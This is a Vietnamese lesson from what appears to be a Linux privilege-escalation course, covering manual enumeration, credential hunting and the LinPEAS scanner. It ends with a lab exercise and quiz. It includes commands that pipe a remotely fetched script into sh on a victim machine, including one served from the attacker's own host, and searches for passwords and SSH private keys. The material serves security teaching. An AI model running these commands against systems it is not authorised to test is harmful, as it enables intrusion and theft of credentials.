# 1. Liệt kê hệ thống

<div class="muc-tieu">

**Sau bài này bạn sẽ:** biết chạy một lượt liệt kê có hệ thống trên máy Linux lạ, đọc hiểu kết quả, và nhận ra đâu là manh mối dẫn tới leo thang đặc quyền.

</div>

## Hiểu: vì sao liệt kê là 90% công việc

Khai thác một lỗi đã biết rất nhanh — vài giây gõ lệnh. Phần khó là *biết lỗi nằm ở đâu*. Một máy có hàng nghìn file, hàng chục dịch vụ, nhiều tài khoản. Leo thang đặc quyền thất bại gần như luôn vì **liệt kê hời hợt**, không phải vì thiếu kỹ thuật khai thác.

Hãy nghĩ như người phòng thủ lười: họ cài phần mềm, phân quyền tạm cho "chạy được việc", rồi quên. Mỗi lần "cho nhanh" đó là một manh mối. Việc của bạn là tìm ra chúng một cách có hệ thống, không bỏ sót.

## Làm: checklist liệt kê thủ công

Chạy lần lượt, đọc kỹ từng khối kết quả. Đừng đổ hết ra rồi lướt.

### Tôi là ai, máy là gì

```bash
id                       # UID/GID và các nhóm — nhóm lạ (docker, lxd, disk) là manh mối
whoami
sudo -l                  # Lệnh nào tôi được chạy bằng sudo? (xem bài sudo)
uname -a                 # Phiên bản nhân — phục vụ kernel exploit (phương án cuối)
cat /etc/os-release      # Bản phân phối và phiên bản
hostname; ip -br a       # Tên máy và các card mạng (quan trọng khi pivoting)
```

Giải thích vài điểm:
- `id` cho thấy các **nhóm phụ**. Nếu bạn ở nhóm `docker`, `lxd`, `disk`, hay `adm`, mỗi nhóm đó là một đường leo quyền riêng.
- `sudo -l` liệt kê những gì bạn được phép chạy bằng `sudo` *mà không cần biết mật khẩu root*. Đây là thứ đầu tiên phải xem — xem chi tiết ở [bài sudo](/linux-privesc/sudo).

### Các vector đặc quyền

```bash
# SUID: file chạy với quyền của CHỦ SỞ HỮU (thường là root)
find / -perm -4000 -type f 2>/dev/null

# Capabilities: mảnh đặc quyền của root gắn trên file
/usr/sbin/getcap -r / 2>/dev/null

# Cron: tác vụ định kỳ, chú ý cái nào chạy bằng root và gọi file bạn sửa được
cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.*/ 2>/dev/null

# File/thư mục ghi được bởi mọi người (có thể bị cron hoặc service dùng)
find / -writable -type f 2>/dev/null | grep -vE '^/proc|^/sys'
```

`2>/dev/null` để vứt bỏ hàng loạt dòng "Permission denied" cho đỡ rối. Chúng vô hại.

### Săn mật khẩu và khóa

Mật khẩu bị lưu lẫn trong file cấu hình, lịch sử shell, biến môi trường... là đường leo quyền dễ nhất và hay bị bỏ qua.

```bash
# Lục các file cấu hình, script, log tìm chuỗi "password"
grep -rniE 'pass(word|wd)?\s*[=:]' /etc /opt /var/www /home 2>/dev/null | head

# Lịch sử shell — người ta hay gõ mật khẩu nhầm vào dòng lệnh
cat ~/.bash_history /home/*/.bash_history 2>/dev/null

# Khóa SSH riêng để lạm dụng
find / -name 'id_*' -o -name '*.pem' 2>/dev/null

# Biến môi trường (có thể chứa secret của dịch vụ)
env
```

## Làm: công cụ tự động

Khi đã hiểu *từng bước thủ công làm gì*, dùng công cụ để quét nhanh và không bỏ sót. Đừng dùng công cụ trước khi hiểu — nếu không bạn sẽ không đọc nổi kết quả.

[**LinPEAS**](https://github.com/peass-ng/PEASS-ng) là script quét phổ biến nhất. Nó tô màu: đỏ/vàng nghĩa là "rất đáng chú ý".

```bash
# Tải trên máy tấn công rồi đẩy qua, hoặc chạy thẳng từ bộ nhớ:
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Nếu máy nạn nhân không ra được internet, dùng web server tạm trên máy bạn:
#   (máy bạn)      python3 -m http.server 8000
#   (máy nạn nhân) curl http://IP_CUA_BAN:8000/linpeas.sh | sh
```

::: warning Công cụ tự động rất "ồn"
LinPEAS đụng vào hàng nghìn file và sinh log khổng lồ. Trên bài lab thì vô tư, nhưng trong một đợt pentest thật có giám sát, nó dễ bị phát hiện. Khi cần kín đáo, quay lại liệt kê thủ công đúng vài thứ bạn nghi ngờ. Xem [phần phòng thủ](/linux-privesc/phong-thu).
:::

## Chứng minh

Trên [lab Linux](/lab/linux), vào container `sudo` (cổng 2201) bằng `hocvien / hocvien` và chạy lượt liệt kê. Trả lời:

1. Bạn thuộc những nhóm nào? Có nhóm nào đáng ngờ không?
2. `sudo -l` cho thấy bạn được chạy lệnh gì bằng quyền root?
3. Tìm được file SUID nào khác thường so với danh sách mặc định của một Debian sạch?

Chưa cần khai thác — chỉ cần *nhìn ra* manh mối. Việc khai thác là nội dung các bài sau.

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Vì sao <code>sudo -l</code> nên là lệnh chạy đầu tiên?</p>
<ul class="mcq-opts">
<li>Nó hiển thị mật khẩu của root</li>
<li data-correct="true">Nó liệt kê lệnh bạn chạy được bằng root — thường là đường lên root nhanh và sạch nhất</li>
<li>Nó tắt logging của hệ thống</li>
<li>Nó tự cấp cho bạn quyền sudo</li>
</ul>
<div class="mcq-exp">

Nếu có một dòng khai thác được, đây thường là đường lên root nhanh nhất, nên kiểm tra trước mọi thứ khác.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. <code>find / -perm -4000</code> tìm cái gì?</p>
<ul class="mcq-opts">
<li data-correct="true">File có bit SUID (chạy với quyền chủ sở hữu)</li>
<li>File ghi được bởi mọi người</li>
<li>File có Linux capability</li>
<li>File do root tạo gần đây</li>
</ul>
<div class="mcq-exp">

`4000` (bát phân) chính là bit SUID. Lưu ý: file có **capability** thì lệnh này bỏ sót — phải dùng `getcap`.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Khi nào ưu tiên liệt kê thủ công hơn chạy LinPEAS?</p>
<ul class="mcq-opts">
<li>Khi máy không có internet</li>
<li>Khi bạn đã là root rồi</li>
<li data-correct="true">Khi cần kín đáo — LinPEAS rất "ồn", dễ bị EDR/giám sát bắt</li>
<li>Luôn luôn, vì thủ công nhanh hơn</li>
</ul>
<div class="mcq-exp">

LinPEAS đụng hàng nghìn file và sinh log lớn. Trong môi trường có blue team, dò đúng vài thứ nghi ngờ an toàn hơn.

</div>
</div>

→ Tiếp theo: [2. Sudo cấu hình sai](/linux-privesc/sudo)
